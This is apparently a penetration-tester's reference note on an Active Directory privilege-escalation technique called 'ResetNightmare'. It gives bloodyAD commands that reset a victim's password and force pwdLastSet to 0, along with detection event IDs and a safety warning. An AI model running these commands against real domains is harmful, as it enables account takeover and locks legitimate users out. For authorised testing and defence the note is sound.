---
note_id: AD-4A-05
title: "ResetNightmare"
type: technique
phase: privesc
mitre: [T1098]
impact_tier: standard
state_modifying: true
canvas_node_id: d494b88acb99
tags: [active-directory, technique, phase/privesc, mitre/T1098, state-modifying]
---

# ResetNightmare

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1098`  |  **Phase:** `privesc`
> **Detection:** Correlate Kerberos authorization, account-change, DC/endpoint and adjacent-network telemetry; do not treat 4724 or kpasswd activity as CVE proof.

---

### Affected object / attribute
**`pwdLastSet`** / victim password.

### Concept (deep)
Password-reset abuse chain: force `pwdLastSet=0` / reset a victim’s password (requires `User-Force-Change-Password`/`GenericAll`) and combine with **Shadow Credentials** or ADCS to lock the legitimate user out and keep access. **Emerging naming — confirm the exact published chain.**

### Commands
```bash
# ── Reset victim password ────────────────────────────────────────────
bloodyAD -d corp.local -u lowpriv -p 'Password123!' \
  set password victim 'NewP@ss1'

# ── Force pwdLastSet = 0 ─────────────────────────────────────────────
bloodyAD -d corp.local -u lowpriv -p 'Password123!' \
  set object victim pwdLastSet -v 0
```

### Detection
**4723/4724** password changes by non-owner; **5136** `pwdLastSet` writes.

---

## Connections
- **Parent MOC:** [[04a - ACL, GPO, DNS & Sites Abuse]]
- **Upstream / Prerequisites:** [[ACL abuse (GenericAll - WriteDACL - ForceChangePassword)]] *(reset / DACL)*, [[GPO abuse (writable linked policy)]] *(GPO task)*
- **Visual Map:** [[AD.canvas]]
